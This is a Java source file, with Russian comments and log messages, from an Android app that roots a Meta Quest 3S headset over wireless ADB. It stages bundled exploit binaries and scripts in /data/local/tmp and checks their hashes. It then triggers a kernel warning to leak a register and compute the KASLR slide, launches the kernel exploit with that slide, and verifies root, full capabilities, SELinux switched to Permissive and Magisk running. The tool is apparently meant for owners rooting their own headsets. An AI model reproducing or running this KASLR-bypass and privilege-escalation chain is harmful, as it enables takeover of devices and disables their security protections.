package com.pryanik.questroot;

import android.content.ContentResolver;
import android.content.ContentValues;
import android.content.Context;
import android.net.Uri;
import android.provider.MediaStore;

import com.trinadhthatakula.wadb.WadbShellResult;

import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * Логика получения root прямо на шлеме (порт RootFlow.java / root.ps1):
 * проверка версии → копирование payload → проба KASLR → эксплойт → проверка root.
 */
public final class RootFlow {

    public interface Log {
        void log(String line);
    }

    public static final class Result {
        public final boolean ok;
        public final boolean alreadyRoot;
        public final String message;

        private Result(boolean ok, boolean alreadyRoot, String message) {
            this.ok = ok;
            this.alreadyRoot = alreadyRoot;
            this.message = message;
        }

        public static Result success(String message) { return new Result(true, false, message); }
        public static Result alreadyRoot(String message) { return new Result(true, true, message); }
        public static Result failure(String message) { return new Result(false, false, message); }
    }

    public static final String DEVICE_NAME = "panther";
    public static final String DEVICE_BUILD = "4183210031400610";
    public static final String DEVICE_KERNEL = "5.10.252-ge3ce31dc3774";
    private static final long STATIC_CTYPE = Long.parseUnsignedLong("ffffffc009edf178", 16);
    private static final long MAX_SLIDE = 0x3f0000000000L;
    private static final long SLIDE_MASK = 0x1fffffL;

    public static final String[] ASSET_NAMES = {
            "wq7x_run", "wq7x_kprobe", "buffter_payload.sh", "session.sh", "singularity_magisk.sh",
            "guard.sh", "librootbeer_su.so", "singularity-Magisk.apk", "asuid", "submount", "fixdir",
            "rb_daemon", "rb_su"
    };

    private static final Map<String, String> EXPECTED_HASHES = new LinkedHashMap<>();
    static {
        EXPECTED_HASHES.put("wq7x_run", "803c197d71654866a576daa7ef7ce1ac17ac93a5d4b7a68ecbb16250d5e2792e");
        EXPECTED_HASHES.put("wq7x_kprobe", "343771e9a7429ce899b42a13d004155a143fc460fdcccaeffcfca0a144013b82");
        EXPECTED_HASHES.put("buffter_payload.sh", "d16fbee12664b61578556a638b6a4c6c1060613051e412d0e1ce6ae4091883b3");
        EXPECTED_HASHES.put("session.sh", "6983412819fbe172bac2ee8a4b522745f10d9de3b2c6a73bd75d1b3292bec495");
        EXPECTED_HASHES.put("singularity_magisk.sh", "9be9239aca86544bbd06ff7311e07ea201045ac05cf47e5a2651473dd95db379");
        EXPECTED_HASHES.put("guard.sh", "a1987bfb408706e4b4480dfcc178362109af05e704adad0d60e98614a7cac98f");
        EXPECTED_HASHES.put("librootbeer_su.so", "cbf45960c2087c48b8e612e9bdec15fef161efa536d42be0eb57f1f0ab9dc04c");
        EXPECTED_HASHES.put("singularity-Magisk.apk", "bbf0a5ffa7f170f0a5304facab5b3968add50101e2aff09ecc0e6c9f61580e03");
        EXPECTED_HASHES.put("asuid", "fa951279fb7f4aa598664a1813bc90e9b0116d00305cc625907e2d9c5df00df5");
        EXPECTED_HASHES.put("submount", "699d02403ebe0fe36e0367292fd87bd056cce9a4dc99b5037e77db4d83bfebf1");
        EXPECTED_HASHES.put("fixdir", "7bd0b0ec1bcb0e2605a232a550c6991a2ca484e1b0610a88933e732f2d52066c");
        EXPECTED_HASHES.put("rb_daemon", "aa0235f228ecdd48d743d0f32bdd1d23567f865a11e6d9846c11d1887a23e3f9");
        EXPECTED_HASHES.put("rb_su", "9e43f3e238aebfd4c802a1ad57488a9d3fda839a3964d7507a77dd0fa1f35a5c");
    }

    private static final String[] EXEC_ASSETS = {
            "wq7x_run", "wq7x_kprobe", "buffter_payload.sh", "session.sh", "singularity_magisk.sh",
            "guard.sh", "asuid", "submount", "fixdir", "rb_daemon", "rb_su"
    };

    private final Context appCtx;
    private final ConnectionManager cm;
    private final Log log;

    public RootFlow(Context context, ConnectionManager cm, Log log) {
        this.appCtx = context.getApplicationContext();
        this.cm = cm;
        this.log = log;
    }

    public static String deviceName(String asset) {
        return "buffter_payload.sh".equals(asset) ? "cranberry_payload.sh" : asset;
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException e) { Thread.currentThread().interrupt(); }
    }

    public Result run() {
        try {
            return runInner();
        } catch (Exception e) {
            String msg = e.getMessage();
            if (msg == null || msg.isEmpty()) msg = e.toString();
            return Result.failure(msg);
        }
    }

    private WadbShellResult sh(String cmd, int timeoutMs) throws IOException {
        return cm.shell(cmd, timeoutMs);
    }

    /** Shell с одной попыткой переподключения: WADB-сессия может отвалиться во время эксплойта. */
    private WadbShellResult shReconnect(String cmd, int timeoutMs, long waitMs) throws IOException {
        try {
            return sh(cmd, timeoutMs);
        } catch (IOException first) {
            log.log("  ADB-сессия оборвалась (" + first.getMessage() + "), переподключаюсь…");
            if (!cm.waitConnected(waitMs)) throw first;
            return sh(cmd, timeoutMs);
        }
    }

    private static String marked(String text, String name) {
        if (text == null) return "";
        Matcher m = Pattern.compile("(?m)^" + Pattern.quote(name) + "=(.*)$").matcher(text);
        String last = "";
        while (m.find()) last = m.group(1).trim();
        return last;
    }

    private Result runInner() throws Exception {
        log.log("== Проверяю шлем ==");
        String preCmd = String.join("\n",
                "echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)",
                "echo DEVICE=$(getprop ro.product.device)",
                "echo KERNEL=$(uname -r)",
                "echo BUILD=$(getprop ro.build.version.incremental)",
                "echo SHELL_ID=$(id)",
                "echo ENFORCE=$(getenforce)",
                "echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)",
                "echo SU_ID=$(timeout 10 su -c id 2>/dev/null)",
                "echo PREV_BOOT=$(head -n 1 /data/local/tmp/buffter_exploit.log 2>/dev/null)",
                "echo APP_BOOT_MARKER=$(cat /data/local/tmp/buffter_app_boot_marker 2>/dev/null)",
                "echo PROCS_BEGIN",
                "ps -A -o pid,args",
                "echo PROCS_END");
        WadbShellResult pre = sh(preCmd, 30000);
        String out = pre.getStdout();
        if (out == null || out.trim().isEmpty()) {
            throw new IOException("Не удалось прочитать свойства шлема через ADB: " + combined(pre));
        }
        String bootId = marked(out, "BOOT_ID");
        if (bootId.isEmpty()) throw new IOException("Не удалось прочитать boot id шлема.");
        if (!bootId.matches("[0-9a-fA-F-]{8,64}")) throw new IOException("Boot id необычного вида: '" + bootId + "'");
        String device = marked(out, "DEVICE");
        String kernel = marked(out, "KERNEL");
        String build = marked(out, "BUILD");
        if (!DEVICE_NAME.equals(device)) {
            throw new IOException("Root поддерживается ТОЛЬКО для Meta Quest 3S (panther). Шлем сообщает: '" + device + "'.");
        }
        if (!DEVICE_KERNEL.equals(kernel)) {
            throw new IOException("Root поддерживается ТОЛЬКО для ядра " + DEVICE_KERNEL + ". Шлем сообщает: '" + kernel + "'.");
        }
        if (!DEVICE_BUILD.equals(build)) {
            throw new IOException("Root поддерживается ТОЛЬКО для сборки " + DEVICE_BUILD + ". Шлем сообщает: '" + build + "'.");
        }
        log.log("  Версия подходит: Quest 3S · kernel " + kernel + " · build " + build + " · boot " + bootId);

        String shellId = marked(out, "SHELL_ID");
        String suId = marked(out, "SU_ID");
        if (shellId.contains("uid=0") || suId.contains("uid=0")) {
            String who = !suId.isEmpty() ? suId : shellId;
            log.log("  Root уже активен на этой загрузке.");
            return Result.alreadyRoot(who);
        }
        if (bootId.equals(marked(out, "APP_BOOT_MARKER"))) {
            throw new IOException("На этой загрузке проба/эксплойт уже запускались (boot marker). Перезагрузите шлем и повторите.");
        }
        if (marked(out, "PREV_BOOT").contains("BOOT_ID actual=" + bootId)) {
            throw new IOException("На этой загрузке эксплойт уже запускался (по логу buffter_exploit.log). Перезагрузите шлем и повторите.");
        }
        String enforce = marked(out, "ENFORCE");
        String enforceRaw = marked(out, "ENFORCE_RAW");
        if (!"Enforcing".equals(enforce) || !"1".equals(enforceRaw)) {
            throw new IOException("SELinux перед запуском: " + enforce + " (raw=" + enforceRaw + "). Нужно свежее состояние Enforcing — перезагрузите шлем и повторите.");
        }
        Matcher pm = Pattern.compile("(?s)PROCS_BEGIN\\r?\\n(.*?)\\r?\\nPROCS_END").matcher(out);
        if (pm.find()) {
            List<String> busy = new ArrayList<>();
            for (String ln : pm.group(1).split("\r?\n")) {
                if (ln.contains("wq7x_run") || ln.contains("wq7x_kprobe")) busy.add(ln.trim());
            }
            if (!busy.isEmpty()) {
                throw new IOException("Уже работает другой процесс эксплойта: " + String.join("; ", busy) + ". Дождитесь окончания или перезагрузите шлем.");
            }
        }

        log.log("== Копирую payload ==");
        String stageDir = prepareStage();
        log.log("  Файлы подготовлены: " + stageDir);

        StringBuilder cp = new StringBuilder();
        for (String a : ASSET_NAMES) {
            String dn = deviceName(a);
            cp.append("cp \"").append(stageDir).append("/").append(dn).append("\" \"/data/local/tmp/").append(dn).append("\" || echo CP_FAIL_").append(a).append("\n");
        }
        String stageCmd = String.join("\n",
                "cd /data/local/tmp || exit 1",
                "mkdir -p rb 2>/dev/null",
                "chmod 0777 /data/local/tmp /data/local/tmp/rb 2>/dev/null")
                + "\n" + cp.toString().trim() + "\n"
                + "chmod 755 " + String.join(" ", EXEC_ASSETS) + "\n"
                + "chmod 644 librootbeer_su.so singularity-Magisk.apk\n"
                + "echo STAGE_COPIED";
        WadbShellResult st = sh(stageCmd, 40000);
        String stOut = st.getStdout() == null ? "" : st.getStdout();
        if (!stOut.contains("STAGE_COPIED") || stOut.contains("CP_FAIL_") || st.getExitCode() != 0) {
            throw new IOException("Не удалось скопировать payload на шлем: " + combined(st));
        }

        StringBuilder hashNames = new StringBuilder();
        for (String a : ASSET_NAMES) {
            if (hashNames.length() > 0) hashNames.append(' ');
            hashNames.append(deviceName(a));
        }
        String cleanCmd = String.join("\n",
                "cd /data/local/tmp || exit 1",
                "rm -f buffter_exploit.log buffter_kaslr.log test_payload_result session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log",
                ": > session.log",
                ": > rootbeer_payload_result",
                ": > rootbeer_result",
                ": > rootbeer_daemon.log",
                ": > rootbeer_guard.log",
                "chmod 0666 session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log",
                "sha256sum " + hashNames,
                "echo STAGE_READY");
        WadbShellResult hr = sh(cleanCmd, 20000);
        String hOut = hr.getStdout() == null ? "" : hr.getStdout();
        if (!hOut.contains("STAGE_READY")) {
            throw new IOException("Не удалось подготовить логи на шлеме: " + combined(hr));
        }
        Map<String, String> got = new LinkedHashMap<>();
        Matcher hm = Pattern.compile("(?m)^([0-9a-fA-F]{64})\\s+(.+)$").matcher(hOut);
        while (hm.find()) {
            got.put(hm.group(2).trim(), hm.group(1).toLowerCase(Locale.ROOT));
        }
        for (String a : ASSET_NAMES) {
            String exp = EXPECTED_HASHES.get(a);
            if (exp == null) throw new IOException("Нет ожидаемого хэша для " + a);
            String dn = deviceName(a);
            String g = got.get(dn);
            if (g == null) throw new IOException("На шлеме не найден файл " + dn);
            if (!exp.equals(g)) throw new IOException("Хэш на шлеме не совпал: " + dn + " (получен " + g + ")");
        }
        log.log("  SHA-256 на шлеме совпадают (" + ASSET_NAMES.length + " файлов).");

        String markerCmd = "printf '%s\\n' '" + bootId + "' > /data/local/tmp/buffter_app_boot_marker || exit 1\n"
                + "test \"$(cat /data/local/tmp/buffter_app_boot_marker)\" = '" + bootId + "' || exit 1\n"
                + "echo BOOT_MARKER_SET";
        WadbShellResult mk = sh(markerCmd, 10000);
        if (mk.getStdout() == null || !mk.getStdout().contains("BOOT_MARKER_SET")) {
            throw new IOException("Не удалось записать boot-marker: " + combined(mk));
        }

        // ---------------------------------------------------------- KASLR probe
        log.log("== Проба KASLR (wq7x_kprobe) ==");
        String probeCmd = String.join("\n",
                "echo PROBE_START=$(date '+%m-%d %H:%M:%S')",
                "cd /data/local/tmp || exit 1",
                "timeout -k 2 30 ./wq7x_kprobe >buffter_kaslr.log 2>&1",
                "echo FILTERPROBE_RC=$?",
                "echo ===KERNEL_TAIL===",
                "logcat -b kernel -d -t 512");
        String probeOut = null;
        for (int attempt = 1; attempt <= 3; attempt++) {
            WadbShellResult pr = sh(probeCmd, 45000);
            String pout = pr.getStdout() == null ? "" : pr.getStdout();
            String rc = marked(pout, "FILTERPROBE_RC");
            if ("0".equals(rc)) { probeOut = pout; break; }
            log.log("  Проба не удалась (код " + rc + "), повтор " + attempt + " из 3…");
            sleep(2000);
        }
        if (probeOut == null) {
            throw new IOException("wq7x_kprobe завершился с ошибкой. Перезагрузите шлем и повторите.");
        }
        String probeStart = marked(probeOut, "PROBE_START");
        if (probeStart.isEmpty()) throw new IOException("Не удалось получить время старта пробы.");
        String kernelTail = probeOut;
        int kt = probeOut.indexOf("===KERNEL_TAIL===");
        if (kt >= 0) kernelTail = probeOut.substring(kt + "===KERNEL_TAIL===".length());

        Warn warn = findWarn(kernelTail);
        if (warn == null) {
            throw new IOException("Проба не дала свежего WARNING process_preds+0x6c8 с Comm: wq7x_kprobe. Перезагрузите шлем и повторите.");
        }
        if (warn.stamp.compareTo(probeStart) < 0) {
            throw new IOException("Найден устаревший WARN (" + warn.stamp + "), новее старта пробы (" + probeStart + ") нет. Перезагрузите шлем и повторите.");
        }
        if (Long.compareUnsigned(warn.x28, STATIC_CTYPE) <= 0) {
            throw new IOException("x28=" + Long.toHexString(warn.x28) + " меньше статического _ctype. Перезагрузите шлем.");
        }
        long slide = warn.x28 - STATIC_CTYPE;
        if ((slide & SLIDE_MASK) != 0) {
            throw new IOException("Slide не выровнен на 2 МиБ: " + Long.toHexString(slide) + ". Перезагрузите шлем.");
        }
        if (slide == 0 || slide > MAX_SLIDE) {
            throw new IOException("Slide неправдоподобен: " + Long.toHexString(slide) + ". Перезагрузите шлем.");
        }
        String slideHex = Long.toHexString(slide);
        log.log("  WARN " + warn.stamp + ", x28=" + Long.toHexString(warn.x28) + ", slide=" + slideHex);

        // ---------------------------------------------------------- exploit
        log.log("== Запускаю эксплойт (одна попытка на эту загрузку) ==");
        String exploitCmd = String.join("\n",
                "cd /data/local/tmp || exit 1",
                "rm -f buffter_exploit.log",
                "setsid sh -c './wq7x_run 16000 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 64 1 5 " + slideHex
                        + " >buffter_exploit.log 2>&1; echo EXPLOIT_RC=$? >>buffter_exploit.log' >/dev/null 2>&1 </dev/null &",
                "echo EXPLOIT_STARTED=$!");
        WadbShellResult es = sh(exploitCmd, 20000);
        if (es.getStdout() == null || !es.getStdout().contains("EXPLOIT_STARTED=")) {
            throw new IOException("Не удалось запустить эксплойт: " + combined(es));
        }
        log.log("  Эксплойт запущен. Ждём завершения (до 15 минут, не отключайте шлем)…");

        long deadline = System.currentTimeMillis() + 900000L;
        String exLog = "";
        boolean finished = false;
        while (System.currentTimeMillis() < deadline) {
            sleep(2000);
            try {
                WadbShellResult lr = shReconnect("cat /data/local/tmp/buffter_exploit.log 2>/dev/null", 15000, 30000);
                exLog = lr.getStdout() == null ? "" : lr.getStdout();
            } catch (IOException e) {
                log.log("  Связь с ADB прервалась (" + e.getMessage() + ") — жду переподключения…");
                cm.waitConnected(30000);
                continue;
            }
            if (exLog.contains("BUFFTER_PAYLOAD_DONE") || exLog.contains("EXPLOIT_RC=")) { finished = true; break; }
        }
        if (!finished) {
            throw new IOException("Эксплойт не завершился за 15 минут. Последние строки лога:\n" + tailText(exLog, 12) + "\nПерезагрузите шлем и повторите.");
        }
        if (!exLog.contains("BUFFTER_PAYLOAD_DONE rc=0")) {
            throw new IOException("Эксплойт завершился без BUFFTER_PAYLOAD_DONE rc=0. Хвост лога:\n" + tailText(exLog, 15) + "\nПерезагрузите шлем и повторите.");
        }
        if (!exLog.contains("SESSION_RC=0")) throw new IOException("В логе эксплойта нет SESSION_RC=0. Перезагрузите шлем и повторите.");
        if (!exLog.contains("STAGE1_LEAK") || !exLog.contains("STAGE2_FINAL_ARMED")) {
            throw new IOException("В логе эксплойта нет маркеров STAGE1_LEAK / STAGE2_FINAL_ARMED. Перезагрузите шлем и повторите.");
        }
        if (!Pattern.compile("(?m)^KASLR slide=(?:0x)?" + Pattern.quote(slideHex) + "(\\s|$)").matcher(exLog).find()) {
            throw new IOException("Эксплойт не использовал вычисленный slide " + slideHex + ". Перезагрузите шлем и повторите.");
        }
        if (!Pattern.compile("CapEff:\\s*000001ffffffffff").matcher(exLog).find()) {
            throw new IOException("Лог эксплойта не показывает полный набор capabilities (CapEff=000001ffffffffff).");
        }
        if (!Pattern.compile("(?m)^BRIDGE_ENFORCE_RAW=0\\s*$").matcher(exLog).find()) {
            throw new IOException("Лог эксплойта не показывает SELinux enforce=0.");
        }
        if (!Pattern.compile("(?m)^BRIDGE_GETENFORCE_AFTER=Permissive\\s*$").matcher(exLog).find()) {
            throw new IOException("Лог эксплойта не показывает SELinux Permissive после сессии.");
        }
        log.log("  --- ключевые строки лога эксплойта ---");
        Pattern proof = Pattern.compile("^(BOOT_ID|KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== buffter payload bridge =====|BUFFTER_PAYLOAD_START|BRIDGE_PID=|uid=0\\(root\\)|CapEff:|BRIDGE_ENFORCE_RAW=|BRIDGE_GETENFORCE=|BRIDGE_CONTEXT=|SESSION_RC=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE_AFTER=|BUFFTER_PAYLOAD_DONE|EXPLOIT_RC=)");
        for (String ln : exLog.split("\r?\n")) {
            if (proof.matcher(ln).find()) log.log("  " + ln);
        }

        // ---------------------------------------------------------- verify
        log.log("== Проверяю root ==");
        String verifyCmd = String.join("\n",
                "echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)",
                "echo ENFORCE=$(getenforce)",
                "echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)",
                "echo MAGISKD=$(pidof magiskd)",
                "ls -l /system/bin/su /system/bin/magisk 2>/dev/null",
                "cat /data/local/tmp/rootbeer_result 2>/dev/null");
        String vOut = "";
        IOException verErr = null;
        for (int attempt = 1; attempt <= 5; attempt++) {
            try {
                WadbShellResult ver = shReconnect(verifyCmd, 20000, 30000);
                vOut = ver.getStdout() == null ? "" : ver.getStdout();
                if (vOut.contains("BOOT_ID=")) break;
            } catch (IOException e) {
                verErr = e;
                log.log("  Проверка root: ADB ещё переподключается (" + e.getMessage() + ")…");
                sleep(3000);
            }
        }
        if (vOut.trim().isEmpty() && verErr != null) {
            throw new IOException("Не удалось проверить root: ADB не восстановился (" + verErr.getMessage() + ").");
        }
        if (!bootId.equals(marked(vOut, "BOOT_ID"))) {
            throw new IOException("Шлем перезагрузился во время выполнения. Запустите заново.");
        }
        String vEnf = marked(vOut, "ENFORCE");
        String vEnfRaw = marked(vOut, "ENFORCE_RAW");
        if (!"Permissive".equals(vEnf) || !"0".equals(vEnfRaw)) {
            throw new IOException("SELinux после эксплойта: " + vEnf + " (raw=" + vEnfRaw + "), ожидалось Permissive/0.");
        }
        if (!vOut.contains("ROOTBEER_RESULT=1")) {
            throw new IOException("В /data/local/tmp/rootbeer_result нет ROOTBEER_RESULT=1.");
        }
        String magiskd = marked(vOut, "MAGISKD");
        if (magiskd.isEmpty()) throw new IOException("Процесс magiskd не запущен.");
        WadbShellResult su = shReconnect("su -c id", 15000, 30000);
        String suOut = su.getStdout() == null ? "" : su.getStdout();
        if (!suOut.contains("uid=0")) {
            throw new IOException("su -c id не вернул uid=0: " + suOut.trim());
        }
        try {
            WadbShellResult gr = shReconnect("pm grant com.pryanik.questroot android.permission.WRITE_SECURE_SETTINGS", 20000, 30000);
            String grOut = combined(gr);
            if (grOut.isEmpty()) {
                log.log("  Право WRITE_SECURE_SETTINGS выдано приложению — после перезагрузки оно сможет само включать отладку.");
            } else {
                log.log("  pm grant: " + grOut);
            }
        } catch (Exception e) {
            log.log("  Не удалось выдать WRITE_SECURE_SETTINGS: " + e.getMessage());
        }
        log.log("============================================================");
        log.log("  ROOT ПОЛУЧЕН!");
        log.log("============================================================");
        log.log("  " + suOut.trim());
        log.log("  magiskd pid: " + magiskd + ", SELinux: " + vEnf);
        log.log("Root рантаймовый: разделы не изменяются, после перезагрузки шлема root пропадёт.");
        log.log("На этой загрузке повторный запуск невозможен (одна попытка на boot).");
        return Result.success(suOut.trim() + " · magiskd " + magiskd + " · SELinux " + vEnf);
    }

    // ------------------------------------------------------------------ staging
    private String prepareStage() throws IOException {
        File ext = appCtx.getExternalFilesDir(null);
        if (ext == null) throw new IOException("Нет внешнего каталога приложения для staging.");
        File stage = new File(ext, "stage");
        if (!stage.exists() && !stage.mkdirs()) throw new IOException("Не удалось создать каталог staging: " + stage);
        for (String a : ASSET_NAMES) {
            String dn = deviceName(a);
            File f = new File(stage, dn);
            copyAsset(a, f);
        }
        String path = stage.getAbsolutePath();
        WadbShellResult r = sh("test -r '" + path + "/wq7x_kprobe' && echo READABLE || echo NOREAD", 15000);
        String ro = r.getStdout() == null ? "" : r.getStdout();
        if (ro.contains("READABLE")) {
            return path;
        }
        log.log("  Shell не может читать " + path + " — копирую payload в Downloads…");
        return stageToDownloads();
    }

    private void copyAsset(String name, File dst) throws IOException {
        try (InputStream in = appCtx.getAssets().open("payload/" + name);
             OutputStream out = new FileOutputStream(dst)) {
            byte[] buf = new byte[65536];
            int n;
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
        } catch (IOException e) {
            throw new IOException("Ассет payload/" + name + " не найден в APK: " + e.getMessage());
        }
    }

    private String stageToDownloads() throws IOException {
        ContentResolver cr = appCtx.getContentResolver();
        String rel = "Download/PryanikQuestROOT/";
        for (String a : ASSET_NAMES) {
            String dn = deviceName(a);
            Uri collection = MediaStore.Downloads.EXTERNAL_CONTENT_URI;
            try {
                cr.delete(collection, MediaStore.MediaColumns.RELATIVE_PATH + "=? AND " + MediaStore.MediaColumns.DISPLAY_NAME + "=?",
                        new String[]{rel, dn});
            } catch (Exception ignored) { }
            ContentValues v = new ContentValues();
            v.put(MediaStore.MediaColumns.DISPLAY_NAME, dn);
            v.put(MediaStore.MediaColumns.MIME_TYPE, "application/octet-stream");
            v.put(MediaStore.MediaColumns.RELATIVE_PATH, rel);
            Uri uri = cr.insert(collection, v);
            if (uri == null) throw new IOException("MediaStore не создал файл " + dn);
            try (InputStream in = appCtx.getAssets().open("payload/" + a);
                 OutputStream out = cr.openOutputStream(uri)) {
                if (out == null) throw new IOException("MediaStore не открыл поток для " + dn);
                byte[] buf = new byte[65536];
                int n;
                while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
            }
        }
        String path = "/sdcard/Download/PryanikQuestROOT";
        WadbShellResult r = sh("test -r '" + path + "/wq7x_kprobe' && echo READABLE || echo NOREAD", 15000);
        String ro = r.getStdout() == null ? "" : r.getStdout();
        if (!ro.contains("READABLE")) {
            throw new IOException("ADB shell не видит файлы payload ни в staging, ни в " + path);
        }
        return path;
    }

    // ------------------------------------------------------------------ helpers
    private static String combined(WadbShellResult r) {
        if (r == null) return "";
        String s = r.getStdout() == null ? "" : r.getStdout();
        String e = r.getStderr() == null ? "" : r.getStderr();
        return (s + (e.isEmpty() ? "" : "\n" + e)).trim();
    }

    private static String tailText(String text, int count) {
        String[] lines = text.split("\r?\n");
        int from = Math.max(0, lines.length - count);
        StringBuilder sb = new StringBuilder();
        for (int i = from; i < lines.length; i++) {
            if (lines[i].trim().isEmpty()) continue;
            if (sb.length() > 0) sb.append('\n');
            sb.append(lines[i]);
        }
        return sb.toString();
    }

    private static final class Warn {
        boolean preds;
        boolean comm;
        long x28;
        String stamp = "";
    }

    private static Warn findWarn(String logText) {
        Warn best = null;
        Warn cur = null;
        for (String raw : logText.split("\r?\n")) {
            String t = raw.trim();
            if (t.contains("WARNING: CPU:")) {
                if (cur != null && cur.preds && cur.comm && cur.x28 != 0 && !cur.stamp.isEmpty()) best = cur;
                cur = new Warn();
                Matcher m = Pattern.compile("^(\\d\\d-\\d\\d \\d\\d:\\d\\d:\\d\\d)").matcher(raw.trim());
                if (m.find()) cur.stamp = m.group(1);
                if (t.contains("process_preds+0x6c8")) cur.preds = true;
            } else if (cur != null) {
                if (t.contains("---[ end trace")) {
                    if (cur.preds && cur.comm && cur.x28 != 0 && !cur.stamp.isEmpty()) best = cur;
                    cur = null;
                } else {
                    if (t.contains("Comm: wq7x_kprobe")) cur.comm = true;
                    if (t.contains("process_preds+0x6c8")) cur.preds = true;
                    Matcher mx = Pattern.compile("x28:\\s*([0-9a-fA-F]{8,16})").matcher(t);
                    if (mx.find()) {
                        try { cur.x28 = Long.parseUnsignedLong(mx.group(1), 16); } catch (NumberFormatException ignored) { }
                    }
                }
            }
        }
        if (cur != null && cur.preds && cur.comm && cur.x28 != 0 && !cur.stamp.isEmpty()) best = cur;
        return best;
    }
}
